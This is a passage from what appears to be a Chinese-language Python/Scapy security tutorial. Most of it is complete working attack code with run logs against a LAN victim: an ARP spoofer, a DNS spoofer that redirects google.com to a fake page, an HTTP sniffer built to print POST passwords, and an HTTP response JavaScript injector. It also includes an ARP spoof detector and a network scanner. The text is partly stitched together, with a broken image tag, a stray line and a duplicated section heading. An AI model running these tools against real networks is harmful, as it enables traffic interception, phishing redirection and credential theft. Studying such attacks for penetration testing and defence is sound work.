
接下来，让我们使用 `argparse` 模块解析命令行参数并运行我们的主 `arpspoof()` 函数：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ARP spoof script")
    parser.add_argument("target", help="Victim IP Address to ARP poison")
    parser.add_argument("host", help="Host IP Address, the host you wish to intercept packets for (usually the gateway)")
    parser.add_argument("-v", "--verbose", action="store_true", help="verbosity, default is True (simple message each second)")
    args = parser.parse_args()
    target, host, verbose = args.target, args.host, args.verbose
    # start the attack
    arpspoof(target, host, verbose)
```

太好了，我们使用 `argparse` 从命令行获取目标和主机 IP 地址，然后运行主代码。

## 运行代码

在我的设置中，我想欺骗一个 IP 地址为 `192.168.1.100` 的目标设备。网关（路由器）IP 地址是 `192.168.1.1`。因此，以下是我的命令：

```bash
$ python arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
```

以下是输出：

![](img/image-zen1rrhq.jpg)

注意：ARP 欺骗脚本应以 root/管理员权限运行。如果你使用的是 Linux，请在命令前加上 `sudo`。如果你使用的是 Windows，请以管理员身份运行你的 IDE 或命令行提示符。否则，将引发错误。

我传递了 `--verbose` 只是为了看看发生了什么，所以 `192.168.1.100` 正在被成功地 ARP 欺骗。如果我转到 `192.168.1.100` 并使用 `arp` 命令检查 ARP 缓存，我看到以下内容：

![](img/image-vj2mvq8p.jpg)

你会看到攻击者的 MAC 地址（在这种情况下是 `192.168.1.105`）与网关的相同。我们完全被愚弄了！

在攻击者的机器上，当你单击 CTRL+C 关闭程序时，以下是恢复过程的屏幕截图：

![](img/image-2okihgrq.jpg)

回到受害者机器，你会看到网关的原始 MAC 地址已恢复：

![](img/image-jynih8ry.jpg)

现在，你可能会说，成为中间人有什么好处？嗯，这是主要问题。事实上，只要你对 Scapy 或任何其他中间人工具有很好的经验，你可以做很多事情；可能性是无穷无尽的。

例如，你可以在 HTTP 响应中注入 javascript 代码，DNS 欺骗你的目标，拦截文件并实时修改它们，进行网络嗅探、监控等等。

这正是我们将在本章的其余部分中所做的。但首先，让我们看看如何使用相同的武器 Scapy 检测这些类型的攻击！

## 检测 ARP 欺骗攻击

在上一节中，我们使用 Scapy 构建了一个 ARP 欺骗脚本。一旦正确建立，任何旨在发送给目标主机的流量都将首先发送到攻击者的主机，然后转发给原始用户。

我们将构建的 ARP 欺骗检测器背后的基本思想是不断嗅探网络中的数据包（被动监控或扫描）。一旦收到 ARP 数据包，我们分析两个组件：

1. 源 MAC 地址（可能被欺骗）。
2. 发送者的真实 MAC 地址（我们可以通过发起源 IP 地址的 ARP 请求轻松获取）。

然后我们比较两者。如果它们不同，那么我们肯定正在遭受 ARP 欺骗攻击！

让我们开始编写代码。打开一个名为 `arp_spoof_detector.py` 的新 Python 文件并导入 Scapy：

```python
from scapy.all import Ether, ARP, srp, sniff, conf
```

让我们获取我们在上一节中定义的 `get_mac()` 函数，该函数发出 ARP 请求并检索网络中给定 IP 地址的真实 MAC 地址：

```python
def get_mac(ip):
    """Returns the MAC address of `ip`, if it is unable to find it
    for some reason, throws `IndexError`"""
    p = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip)
    result = srp(p, timeout=3, verbose=False)[0]
    return result[0][1].hwsrc
```

之后，我们将使用的 `sniff()` 函数接受一个回调，该回调应用于每个嗅探的数据包。让我们定义它：

```python
def process(packet):
    """Processes a single ARP packet, if it is an ARP response and
    the real MAC address of the target is different from the one
    in the ARP response, prints a warning"""
    # if the packet is an ARP packet
    if packet.haslayer(ARP):
        # if it is an ARP response (ARP reply)
        if packet[ARP].op == 2:
            try:
                # get the real MAC address of the sender
                real_mac = get_mac(packet[ARP].psrc)
                # get the MAC address from the packet sent to us
                response_mac = packet[ARP].hwsrc
                # if they're different, definetely there is an attack
                if real_mac != response_mac:
                    print(f"[!] You are under attack, REAL-MAC: {real_mac.upper()}, FAKE-MAC: {response_mac.upper()}")
            except IndexError:
                # unable to find the real mac
                # may be a fake IP or firewall is blocking packets
                pass
```

顺便说一句，Scapy 在名为 `op` 的字段中编码 ARP 数据包的类型，`op` 代表操作。默认情况下，`op` 是 1 或“who-has”，这是一个 ARP 请求，2 或“is-at”是 ARP 回复。

正如你所看到的，上述函数检查 ARP 数据包。更准确地说，ARP 回复，然后比较真实 MAC 地址和响应 MAC 地址（在数据包本身中发送）。

我们现在需要做的就是使用上面编写的回调调用 `sniff()` 函数：

```python
if __name__ == "__main__":
    import sys
    try:
        iface = sys.argv[1]
    except IndexError:
        iface = conf.iface
    sniff(store=False, prn=process, iface=iface)
```

我们从命令行获取接口名称；如果未传递，我们使用 Scapy 选择的默认接口。

我们将 `False` 传递给 `store` 属性，该属性告诉 `sniff()` 函数丢弃嗅探的数据包，而不是将它们存储在内存中。当脚本运行很长时间时，这很有用。

当你尝试运行脚本时，显然什么都不会发生，但是当攻击者试图像下图所示那样欺骗你的 ARP 缓存时：

![](img/image-fdst4hw1.png)

ARP 欺骗检测器（显然在另一台机器上运行）将自动响应：

![](img/image-rryt901c.png)

就是这样！你可以使用 `playsound` 库在检测到时播放警报。

要防止此类中间人攻击，你需要使用动态 ARP 检查，这是托管交换机上的一个安全功能，用于拒绝无效和恶意的 ARP 数据包。

## DNS 欺骗

在前面的章节中，我们讨论了 ARP 欺骗以及如何使用 Scapy 库成功执行此攻击。然而，在本节中，我们将看到在 ARP 欺骗之后完成的一种令人兴奋的攻击。

### 什么是 DNS

域名系统（DNS）服务器将人类可读的域名（例如 `google.com`）转换为用于连接服务器和客户端的 IP 地址。

例如，如果用户想要连接到 `google.com`，用户的机器将自动向 DNS 服务器发送请求，说“我想要 `google.com` 的 IP 地址”，如下图所示：

![](img/image-a83y1ybe.jpg)

服务器将响应相应的域名 IP 地址：

![](img/image-m8t8guem.jpg)

然后用户将正常连接到服务器：

![](img/image-uh4uz86s.jpg)

好的，这是正常的，但如果用户和互联网之间有一台中间人机器呢？嗯，那个中间人可以是 DNS 欺骗器！

### 什么是 DNS 欺骗

正如维基百科所说：“DNS 欺骗，也称为 DNS 缓存中毒，是一种计算机安全黑客形式，其中损坏的域名系统数据被引入 DNS 解析器的缓存，导致名称服务器返回不正确的结果记录，例如 IP 地址。这导致流量被转移到攻击者的计算机（或任何其他计算机）。”（维基百科）

但我们要使用的方法有点不同。让我们看看它的实际操作：

![](img/image-a4hmrjej.jpg)

由于攻击者在中间，他们收到该 DNS 请求，指示“`google.com` 的 IP 地址是什么”，然后他们将该请求转发到 DNS 服务器，如下图所示：

![](img/image-oyn1h0m8.jpg)

如果 DNS 服务器收到合法请求，它将响应有效的 DNS 响应：

![](img/image-60393h54.jpg)

攻击者现在收到了包含 `google.com` 真实 IP 地址的 DNS 响应，但会将此 IP 地址更改为恶意的假 IP（在这种情况下，它可以是他们的网络钓鱼 Web 服务器，或其他任何东西）：

![](img/image-hn417mim.jpg`

这样，当用户在浏览器中输入 `google.com` 时，他们将看到攻击者的假页面而没有注意到！

让我们看看如何使用 Python 中的 Scapy 实现此攻击。

### 编写脚本

首先，我需要提到我们将使用 `NetfilterQueue` 库，该库提供对 Linux 中与 `iptables` 规则匹配的数据包的访问（因此这仅适用于 Linux 发行版）。

正如你可能猜测的那样，我们需要插入一个 `iptables` 规则，打开 Linux 终端（攻击者的机器）并键入：

```bash
$ iptables -I FORWARD -j NFQUEUE --queue-num 0
```

此规则表示每当转发数据包时，将其重定向（`-j` 表示跳转）到 Netfilter 队列号 0。这将使我们能够将所有转发的数据包重定向到我们的 Python 代码中。

现在，让我们安装所需的依赖项：

```bash
$ pip install netfilterqueue scapy
```

创建一个名为 `dns_spoof.py` 的新 Python 文件。让我们导入模块：

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue
import os
from colorama import Fore, init

# define some colors
GREEN = Fore.GREEN
RESET = Fore.RESET

# init the colorama module
init()
```

让我们定义 DNS 字典：

```python
# DNS mapping records, feel free to add/modify this dictionary
# for example, google.com will be redirected to 192.168.1.117
dns_hosts = {
    "google.com": "192.168.1.117",
    "stackoverflow.com": "35.169.197.241",
}
```

上面的字典将每个域映射到另一个域或 IP 地址。例如，`google.com` 将解析为恶意 IP `192.168.1.117`，`stackoverflow.com` 将映射到 `httpbin.org` 的 IP 地址，只是一个例子。

接下来，我定义两个实用函数，它们将在我们的数据包修改期间帮助我们：

```python
# a function to check whether two domains are the same regardless of www.
def is_same_domain(domain1, domain2):
    """Checks whether two domains are the same regardless of www.
    For instance, `www.google.com` and `google.com` are the same domain."""
    # remove the www. if exists
    domain1 = domain1.replace("www.", "")
    domain2 = domain2.replace("www.", "")
    # return the result
    return domain1 == domain2

# a function to get the modified IP of domains in dns_hosts dictionary
def get_modified_ip(qname, dns_hosts=dns_hosts):
    """Checks whether `domain` is in `dns_hosts` dictionary.
    If it is, returns the modified IP address, otherwise returns None."""
    for domain in dns_hosts:
        if is_same_domain(qname, domain):
            # if the domain is in our record
            # return the modified IP
            return dns_hosts[domain]
```

`is_same_domain()` 函数检查两个域是否相同，无论 `www.` 如何，因为 DNS 数据包中的某些域以 `www.` 开头。

`get_modified_ip()` 遍历我们制作的 `dns_hosts` 字典，并查看 DNS 查询的 `qname` 是否在该字典中；我们使用 `is_same_domain()` 函数来比较 `qname` 和字典中的每个域。

`NetfilterQueue()` 对象将需要一个回调，每当转发数据包时调用。让我们实现它：

```python
def process_packet(packet):
    """Whenever a new packet is redirected to the netfilter queue,
    this callback is called."""
    # convert netfilter queue packet to scapy packet
    scapy_packet = IP(packet.get_payload())
    if scapy_packet.haslayer(DNSRR):
        # if the packet is a DNS Resource Record (DNS reply)
        # modify the packet
        try:
            scapy_packet = modify_packet(scapy_packet)
        except IndexError:
            # not UDP packet, this can be IPerror/UDPerror packets
            pass
        # set back as netfilter queue packet
        packet.set_payload(bytes(scapy_packet))
    # accept the packet
    packet.accept()
```

我们在这里所做的只是将 `NetfilterQueue()` 数据包转换为 Scapy 数据包，然后检查它是否是 DNS 响应。如果是这种情况，我们需要使用 `modify_packet(packet)` 函数修改它。让我们定义它：

```python
def modify_packet(packet):
    """Modifies the DNS Resource Record `packet` (the answer part)
    to map our globally defined `dns_hosts` dictionary.
    For instance, whenever we see a google.com answer, this function replaces
    the real IP address (172.217.19.142) with fake IP address (192.168.1.117)"""
    # get the DNS question name, the domain name
    qname = packet[DNSQR].qname
    # decode the domain name to string and remove the trailing dot
    qname = qname.decode().strip(".")
    # get the modified IP if it exists
    modified_ip = get_modified_ip(qname)
    if not modified_ip:
        # if the website isn't in our record
        # we don't wanna modify that
        print("no modification:", qname)
        return packet
    # print the original IP address
    print(f"{GREEN}[+] Domain: {qname}{RESET}")
    print(f"{GREEN}[+] Original IP: {packet[DNSRR].rdata}{RESET}")
    print(f"{GREEN}[+] Modifed (New) IP: {modified_ip}{RESET}")
    # craft new answer, overriding the original
    # setting the rdata for the IP we want to redirect (spoofed)
    # for instance, google.com will be mapped to "192.168.1.100"
    packet[DNS].an = DNSRR(rrname=packet[DNSQR].qname, rdata=modified_ip)
    # set the answer count to 1
    packet[DNS].ancount = 1
    # delete checksums and length of packet, because we have modified the packet
    # new calculations are required (scapy will do automatically)
    del packet[IP].len
    del packet[IP].chksum
    del packet[UDP].len
    del packet[UDP].chksum
    # return the modified packet
    return packet
```

现在，让我们在插入 `iptables` 规则后实例化 `NetfilterQueue()` 对象：

```python
if __name__ == "__main__":
    QUEUE_NUM = 0
    # insert the iptables FORWARD rule
    os.system(f"iptables -I FORWARD -j NFQUEUE --queue-num {QUEUE_NUM}")
    # instantiate the netfilter queue
    queue = NetfilterQueue()
```

然后我们需要将 Netfilter 队列号与我们刚刚编写的回调绑定并启动它：

```python
    try:
        # bind the queue number to our callback `process_packet`, and start it
        queue.bind(QUEUE_NUM, process_packet)
        queue.run()
    except KeyboardInterrupt:
        # if want to exit, make sure we
        # remove that rule we just inserted, going back to normal.
        os.system("iptables --flush")
```

我将其包装在 `try`-`except` 中，以检测何时单击 CTRL+C，这样我们就可以删除刚刚插入的 `iptables` 规则。

就是这样，现在在我们执行它之前，记住我们需要成为中间人，所以让我们执行我们在上一节中制作的 ARP 欺骗脚本：

![](img/image-fdst4hw1.png)

现在让我们执行我们刚刚创建的 DNS 欺骗器：

```bash
root@rockikz:~# python dns_spoof.py
```

该脚本正在监听 DNS 响应。让我们转到受害者机器（`192.168.1.105`）并 ping `google.com`：

![](img/image-uwmtn84r.png)

等等，什么？`google.com` 的 IP 地址是 `192.168.1.117`！

让我们尝试在 Chrome 中浏览它：

![](img/image-e90r9348.jpg)

我在 `192.168.1.117`（本地服务器）上设置了一个简单的 Web 服务器，它返回此页面；现在，`google.com` 映射到 `192.168.1.117`！太棒了。

如果你回到攻击者的机器，你会看到目标的浏览活动：

![](img/image-lxtaq9ti.png)

我尝试浏览 `bing.com`，它成功了。然而，转到 `google.com` 映射到我的本地恶意网页！

`stackoverflow.com` 也被转发到 `httpbin.org` 的 IP 地址：

![](img/image-vh05zi02.jpg)

恭喜！你已经成功完成了编写 DNS 欺骗攻击脚本，这并不简单。如果你想结束攻击，只需在 ARP 欺骗器和 DNS 欺骗器脚本上单击 CTRL+C，就可以了。

总而言之，这种方法在网络渗透测试人员中广泛使用，现在，你应该意识到这些攻击。

## 嗅探 HTTP 数据包

### 简介

监控网络对于网络安全工程师来说总是一项有用的任务，因为它使他们能够查看网络中发生的情况，查看和控制恶意流量等。

本节将向你展示如何使用 Python 中的 Scapy 嗅探网络中的 HTTP 数据包。

尽管有其他工具可以捕获流量，例如 Wireshark 或 `tcpdump`。由于这是一本 Python 书籍，我们将使用 Scapy 来嗅探 HTTP 数据包。

我们将构建的脚本背后的基本思想是我们不断嗅探数据包。一旦捕获到 HTTP 请求，我们就从该数据包中提取一些信息并将其打印出来。够简单吗？让我们开始。

在 Scapy 2.4.3+ 中，默认支持 HTTP 数据包。让我们安装 `colorama` 以打印彩色文本：

```bash
$ pip install colorama
```

打开一个名为 `sniff_http.py` 的新 Python 脚本并导入必要的模块：

```python
from scapy.all import *
from scapy.layers.http import HTTPRequest  # import HTTP packet
from colorama import init, Fore

# initialize colorama
init()
# define colors
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
```

我们使用 `colorama` 库定义一些颜色。

### 数据包嗅探

让我们定义处理嗅探的函数：

```python
def sniff_packets(iface=None):
    """Sniff 80 port packets with `iface`, if None (default), then the
    scapy's default interface is used"""
    if iface:
        # port 80 for http (generally), `process_packet` is the callback
        sniff(filter="port 80", prn=process_packet, iface=iface, store=False)
    else:
        # sniff with default interface
        sniff(filter="port 80", prn=process_packet, store=False)
```

正如你可能注意到的，我们在这里指定了端口 80。这是因为 HTTP 的标准端口是 80，所以我们已经过滤掉了不需要的数据包。

我们将 `process_packet()` 函数传递给 `sniff()` 函数作为回调，该回调在每次嗅探数据包时被调用，并将数据包作为参数。让我们实现它：

```python
def process_packet(packet):
    """This function is executed whenever a packet is sniffed"""
    if packet.haslayer(HTTPRequest):
        # if this packet is an HTTP Request, get the requested URL
        url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
        # get the requester's IP Address
        ip = packet[IP].src
        # get the request method
        method = packet[HTTPRequest].Method.decode()
        print(f"\n{GREEN}[+] {ip} Requested {url} with {method}{RESET}")
        if show_raw and packet.haslayer(Raw) and method == "POST":
            # if show_raw flag is enabled, has raw data, and the requested method is "POST", then show raw
            print(f"\n{RED}[*] Some useful Raw data: {packet[Raw].load}{RESET}")
```

我们在这里提取请求的 URL、请求者的 IP 和请求方法，但不要局限于此。尝试使用 `packet.show()` 方法打印整个 HTTP 请求数据包，你会看到你可以从中提取的大量信息。

不要担心 `show_raw` 变量；它只是一个全局标志，指示我们是否打印 POST 原始数据，例如密码、搜索查询等。我们将在脚本的参数中传递它。

现在让我们实现主代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="HTTP Packet Sniffer, this is useful when you're a man in the middle."  \
                        + "It is suggested that you run arp spoof before you use this script, otherwise it'll sniff your local browsing packets")
    parser.add_argument("-i", "--iface", help="Interface to use, default is scapy's default interface")
    parser.add_argument("--show-raw", dest="show_raw", action="store_true", help="Whether to print POST raw data, such as passwords, search queries, etc.")
    # parse arguments
    args = parser.parse_args()
    iface = args.iface
    show_raw = args.show_raw
    # start sniffing
    sniff_packets(iface)
```

## 运行代码

太好了。在我们运行此脚本之前，我们必须成为中间人。因此，让我们针对目标机器运行 ARP 欺骗脚本：

![](img/image-zen1rrhq.jpg)

在我的例子中，网关 IP 是 `192.168.1.1`，目标 IP 是 `192.168.1.100`。你可以使用我们构建的网络扫描器或路由器 Web 界面来获取 IP 地址。

现在让我们运行 `sniff_http.py`：

```bash
$ python http_sniffer.py -i wlan0 --show-raw
```

在 `192.168.1.100`（我的 Windows 机器）上浏览互联网后，我得到了这个输出（在我的攻击机器上）：

```
[+] 192.168.1.100 Requested google.com/ with GET
[+] 192.168.1.100 Requested www.google.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/ with GET
[+] 192.168.1.100 Requested www.thepythoncode.com/contact with GET
```

很酷，对吧？请注意，你也可以使用 `sslstrip` 扩展它，以便也能够嗅探 HTTPS 请求！

好了，这是如何嗅探网络中数据包的快速演示。这是一个例子。你可以根据自己的喜好更改代码并进行实验！

在下一节中，我们将了解如何将代码注入 HTTP 响应；继续加油！

## 将代码注入 HTTP 响应

### 开始

在本节中，你将学习如何使用 Python 中的 Scapy 库将 Javascript（甚至 HTML 和 CSS）代码注入网络中的 HTTP 数据包。

我们将使用 `NetfilterQueue`，它需要 `iptables` 命令。因此，你必须使用 Linux 机器才能使此操作正常工作；通常建议使用 Kali。

如果你尚未安装它们：

```bash
$ pip install scapy==2.4.5 netfilterqueue colorama
```

`NetfilterQueue` 提供对 Linux 上与 `iptables` 规则匹配的数据包的访问。因此，可以修改、丢弃、接受或重新排序数据包。

要开始，让我们导入库并在 `code_injector.py` 脚本中初始化颜色：

```python
from scapy.all import *
from colorama import init, Fore
import netfilterqueue
import re

init()
# define colors
GREEN = Fore.GREEN
RESET = Fore.RESET
```

### 修改数据包

接下来，要绑定到 `NetfilterQueue`，我们必须创建一个接受数据包作为参数的函数，我们将在那里修改数据包。该函数将很长，因此分为两部分：

```python
def process_packet(packet):
    """This function is executed whenever a packet is sniffed"""
    # convert the netfilterqueue packet into Scapy packet
    spacket = IP(packet.get_payload())
    if spacket.haslayer(Raw) and spacket.haslayer(TCP):
        if spacket[TCP].dport == 80:  # HTTP request
            print(f"[*] Detected HTTP Request from {spacket[IP].src} to {spacket[IP].dst}")
            try:
                load = spacket[Raw].load.decode()
            except Exception as e:
                # raw data cannot be decoded, apparently not HTML
                # forward the packet exit the function
                packet.accept()
                return
            # remove Accept-Encoding header from the HTTP request
            new_load = re.sub(r"Accept-Encoding:.*\r\n", "", load)
            # set the new data
            spacket[Raw].load = new_load
            # set IP length header, checksums of IP and TCP to None
            # so Scapy will re-calculate them automatically
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            # set the modified Scapy packet back to the netfilterqueue packet
            packet.set_payload(bytes(spacket))
```

这只是函数的一半：

1. 首先，我们通过将 `packet.get_payload()` 包装在 `IP()` 中，将 `packet` 转换为 Scapy 数据包。
2. 如果数据包是带有 `TCP` 的 `Raw`（某种数据），并且目标端口是 80，那么它肯定是 HTTP 请求。
3. 在 HTTP 请求中，我们查找 `Accept-Encoding` 头（如果可用），然后我们只需删除它，以便我们可以将 HTTP 响应作为原始 HTML 代码获取，而不是某种压缩，例如 `gzip`。
4. 我们还将 IP 数据包的长度和 `IP` 和 `TCP` 的校验和设置为 `None`，这样 Scapy 将自动重新计算它们。

接下来，这是检测 HTTP 响应的另一部分：

```python
        if spacket[TCP].sport == 80:  # HTTP response
            print(f"[*] Detected HTTP Response from {spacket[IP].src} to {spacket[IP].dst}")
            try:
                load = spacket[Raw].load.decode()
            except:
                packet.accept()
                return
            # if you want to debug and see the HTML data
            # print("Load:", load)
            # Javascript code to add, feel free to add any Javascript code
            added_text = "<script>alert('hacked');</script>"
            # or you can add HTML as well!
            # added_text = "<h1>We own you!</h1>"
            # we replace the closing body tag and html tag with our added text
            # so the javascript code will be loaded before the closing body tag
            load = load.replace("</body>", added_text + "</body>")
            # remove Content-Length header since we modified the content
            # and we don't want the browser to complain about the content length
            # since it's not the same anymore
            regex = re.sub(r"Content-Length:.*\r\n", "", load)
            # set the new load
            spacket[Raw].load = load
            # set IP length header, checksums of IP and TCP to None
            # so Scapy will re-calculate them automatically
            spacket[IP].len = None
            spacket[IP].chksum = None
            spacket[TCP].chksum = None
            # set the modified Scapy packet back to the netfilterqueue packet
            packet.set_payload(bytes(spacket))
    # accept the packet
    packet.accept()
```

以下是我们正在做的事情：

1. 如果源端口是 80，那么它是 HTTP 响应。
2. 我们尝试解码 `Raw` 数据；如果失败，我们只需接受数据包并返回。
3. 我们通过将 `</body>` 标签替换为我们的 `added_text` 后跟 `</body>` 标签，将恶意的 Javascript 代码（或 HTML）添加到 `load` 变量中。
4. 我们删除 `Content-Length` 头，因为我们修改了内容，并且我们不希望浏览器抱怨内容长度，因为它不再相同。
5. 我们将新的 `load` 设置为 `Raw` 层，将 IP 长度和校验和设置为 `None`，并将修改后的数据包设置回 `NetfilterQueue` 数据包。

现在，让我们实例化 `NetfilterQueue()` 对象并将其绑定到我们的回调：

```python
if __name__ == "__main__":
    queue = NetfilterQueue()
    try:
        # bind the queue number to our callback `process_packet`, and start it
        queue.bind(0, process_packet)
        queue.run()
    except KeyboardInterrupt:
        # if want to exit, make sure we
        # remove that rule we just inserted, going back to normal.
        os.system("iptables --flush")
```

## 运行代码

在我们运行此脚本之前，我们需要插入 `iptables` 规则：

```bash
$ iptables -I FORWARD -j NFQUEUE --queue-num 0
```

现在，让我们运行代码：

```bash
$ python code_injector.py
```

现在，让我们转到受害者机器并浏览任何网站。我将浏览 `http://example.com`：

![](img/image-9032j32j.jpg)

如你所见，Javascript 代码已成功注入！`alert('hacked')` 已执行，并显示了消息“hacked”。

让我们尝试另一个网站，`http://thepythoncode.com`：

![](img/image-3290j23j.jpg)

它工作了！Javascript 代码已注入到 HTTP 响应中，并且显示了警报。

要停止攻击，只需在脚本上单击 CTRL+C，它将刷新 `iptables` 规则。

# 高级网络扫描器

在本节中，我们将构建一个高级网络扫描器，它在大多数网络设置中都很稳健；我们捆绑了一堆扫描器，例如被动监控、ARP 扫描、UDP 扫描和 ICMP 扫描。我们甚至在其中包含了 DHCP 监听器。除此之外，你将能够编写超过 500 行的 Python 代码，并学习很多关于 Python 类、IP 地址、线程等知识。

### 简介

高级网络扫描器将具有以下功能：

- **被动监控**：监听 ARP 请求和响应以发现网络上的设备。
- **ARP 扫描**：发送 ARP 请求以发现网络上的设备。
- **UDP 扫描**：发送 UDP 数据包以发现网络上的设备。
- **ICMP 扫描**：发送 ICMP 回显请求（ping）以发现网络上的设备。
- **DHCP 监听器**：监听 DHCP 数据包以发现网络上的设备。

我们将使用 `scapy` 库进行数据包操作，使用 `ipaddress` 进行 IP 地址处理，使用 `threading` 进行并发扫描。

### 编写代码

打开一个名为 `advanced_network_scanner.py` 的新 Python 文件并继续：

```python
import scapy.all as scapy
import ipaddress
import threading
import time
import argparse
from collections import defaultdict
```

让我们定义 `AdvancedNetworkScanner` 类：

```python
class AdvancedNetworkScanner:
    def __init__(self, interface, timeout=1):
        self.interface = interface
        self.timeout = timeout
        self.devices = defaultdict(dict)
        self.lock = threading.Lock()
        self.dhcp_devices = []
```

我们使用网络接口、超时、用于存储发现设备的字典、用于线程安全的锁和用于存储 DHCP 设备的列表来初始化扫描器。

现在，让我们为每种扫描技术定义方法：

```python
    def passive_scan(self):
        """Passive scan by listening for ARP packets"""
        print("[*] Starting passive scan...")
        scapy.sniff(iface=self.interface, filter="arp", prn=self._process_arp_packet, store=False, timeout=self.timeout)

    def _process_arp_packet(self, packet):
        """Process ARP packets for passive scanning"""
        if packet.haslayer(scapy.ARP):
            if packet[scapy.ARP].op == 2:  # ARP reply
                ip = packet[scapy.ARP].psrc
                mac = packet[scapy.ARP].hwsrc
                with self.lock:
                    self.devices[ip]["mac"] = mac
                    self.devices[ip]["method"] = "passive"

    def arp_scan(self, target_ip):
        """ARP scan to discover devices"""
        print(f"[*] Starting ARP scan on {target_ip}...")
        arp_request = scapy.ARP(pdst=target_ip)
        broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
        packet = broadcast / arp_request
        answered, _ = scapy.srp(packet, timeout=self.timeout, verbose=0)
        for sent, received in answered:
            ip = received.psrc
            mac = received.hwsrc
            with self.lock:
                self.devices[ip]["mac"] = mac
                self.devices[ip]["method"] = "arp"

    def udp_scan(self, target_ip):
        """UDP scan to discover devices"""
        print(f"[*] Starting UDP scan on {target_ip}...")
        # Send UDP packet to port 53 (DNS)
        packet = scapy.IP(dst=target_ip) / scapy.UDP(dport=53) / scapy.Raw(load=b"\x00" * 10)
        answered, _ = scapy.sr(packet, timeout=self.timeout, verbose=0)
        for sent, received in answered:
            ip = received.src
            with self.lock:
                self.devices[ip]["method"] = "udp"

    def icmp_scan(self, target_ip):
        """ICMP scan to discover devices"""
        print(f"[*] Starting ICMP scan on {target_ip}...")
        packet = scapy.IP(dst=target_ip) / scapy.ICMP()
        answered, _ = scapy.sr(packet, timeout=self.timeout, verbose=0)
        for sent, received in answered:
            ip = received.src
            with self.lock:
                self.devices[ip]["method"] = "icmp"

    def dhcp_listener(self):
        """Listen for DHCP packets"""
        print("[*] Starting DHCP listener...")
        scapy.sniff(iface=self.interface, filter="udp and (port 67 or port 68)", prn=self._process_dhcp_packet, store=False, timeout=self.timeout)

    def _process_dhcp_packet(self, packet):
        """Process DHCP packets"""
        if packet.haslayer(scapy.DHCP):
            options = packet[scapy.DHCP].options
            for option in options:
                if option[0] == "hostname":
                    hostname = option[1].decode()
                    mac = packet[scapy.Ether].src
                    with self.lock:
                        self.dhcp_devices.append({"hostname": hostname, "mac": mac})
```

现在，让我们定义运行所有扫描的主扫描方法：

```python
    def scan(self, target_network):
        """Run all scans on the target network"""
        # Convert target network to IP address list
        network = ipaddress.ip_network(target_network, strict=False)
        target_ips = [str(ip) for ip in network.hosts()]

        # Start passive scan in a separate thread
        passive_thread = threading.Thread(target=self.passive_scan)
        passive_thread.daemon = True
        passive_thread.start()

        # Run ARP scan
        self.arp_scan(target_network)

        # Run UDP scan on a subset of IPs (to avoid too much traffic)
        udp_targets = target_ips[:10]  # Scan first 10 IPs
        for ip in udp_targets:
            self.udp_scan(ip)

        # Run ICMP scan on a subset of IPs
        icmp_targets = target_ips[:10]  # Scan first 10 IPs
        for ip in icmp_targets:
            self.icmp_scan(ip)

        # Start DHCP listener in a separate thread
        dhcp_thread = threading.Thread(target=self.dhcp_listener)
        dhcp_thread.daemon = True
        dhcp_thread.start()

        # Wait for passive scan to complete
        passive_thread.join()

        # Print results
        self.print_results()

    def print_results(self):
        """Print discovered devices"""
        print("\n" + "=" * 60)
        print("Discovered Devices:")
        print("=" * 60)
        print(f"{'IP Address':<20} {'MAC Address':<20} {'Method':<10}")
        print("-" * 60)
        for ip, info in sorted(self.devices.items()):
            mac = info.get("mac", "N/A")
            method = info.get("method", "N/A")
            print(f"{ip:<20} {mac:<20} {method:<10}")
        print("=" * 60)
        if self.dhcp_devices:
            print("\nDHCP Devices:")
            print("-" * 60)
            for device in self.dhcp_devices:
                print(f"Hostname: {device['hostname']}, MAC: {device['mac']}")
```

最后，让我们添加主代码：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Advanced Network Scanner")
    parser.add_argument("target", help="Target network (e.g., 192.168.1.0/24)")
    parser.add_argument("-i", "--interface", default="eth0", help="Network interface (default: eth0)")
    parser.add_argument("-t", "--timeout", type=int, default=1, help="Timeout in seconds (default: 1)")
    args = parser.parse_args()

    scanner = AdvancedNetworkScanner(args.interface, args.timeout)
    scanner.scan(args.target)
```

## 运行代码

让我们运行高级网络扫描器：

```bash
$ python advanced_network_scanner.py 192.168.1.0/24 -i wlan0
```

以下是示例输出：

```
[*] Starting passive scan...
[*] Starting ARP scan on 192.168.1.0/24...
[*] Starting UDP scan on 192.168.1.1...
[*] Starting ICMP scan on 192.168.1.1...
[*] Starting DHCP listener...

============================================================
Discovered Devices:
============================================================
IP Address          MAC Address         Method
------------------------------------------------------------
192.168.1.1         68:f0:0b:b7:83:bf   arp
192.168.1.100       ea:de:ad:be:ef:ff   arp
192.168.1.105       d8:15:6f:55:39:1a   arp
192.168.1.107       c8:00:47:07:38:a6   arp
192.168.1.166       48:10:7e:b2:9b:0a   arp
============================================================

DHCP Devices:
------------------------------------------------------------
Hostname: DESKTOP-PSU2DCJ, MAC: d8:12:65:be:88:af
Hostname: HUAWEI_P30, MAC: 1c:b7:96:ab:ec:f0
```

高级网络扫描器成功使用多种扫描技术发现了设备。你可以通过添加更多扫描方法或改进现有方法来进一步扩展它。

## 章节总结

在本章中，我们使用 Scapy 构建了各种用于数据包操作的 Python 脚本。我们从一个简单的 DHCP 监听器和网络扫描器开始，然后转向更高级的攻击，如 SYN 洪泛、虚假接入点、去认证、ARP 欺骗、DNS 欺骗以及 HTTP 数据包嗅探和注入。最后，我们构建了一个结合多种扫描技术的高级网络扫描器。

这些工具对于网络安全专业人员和渗透测试人员至关重要。但是，请始终负责任地使用它们，并且仅在你有权测试的网络上使用。



**HTML 注入成功！**



# 高级网络扫描器

在本节中，我们将扩展本章开头构建的网络扫描器，以添加以下功能：

- **检测当前网络**：自动检测用户连接的网关、子网和掩码。
- **被动嗅探**：被动嗅探网络中的数据包，并将任何新检测到的设备添加到我们的列表中。
- **在线 IP 范围扫描**：能够对任何在线 IP 地址范围进行 IP 扫描。
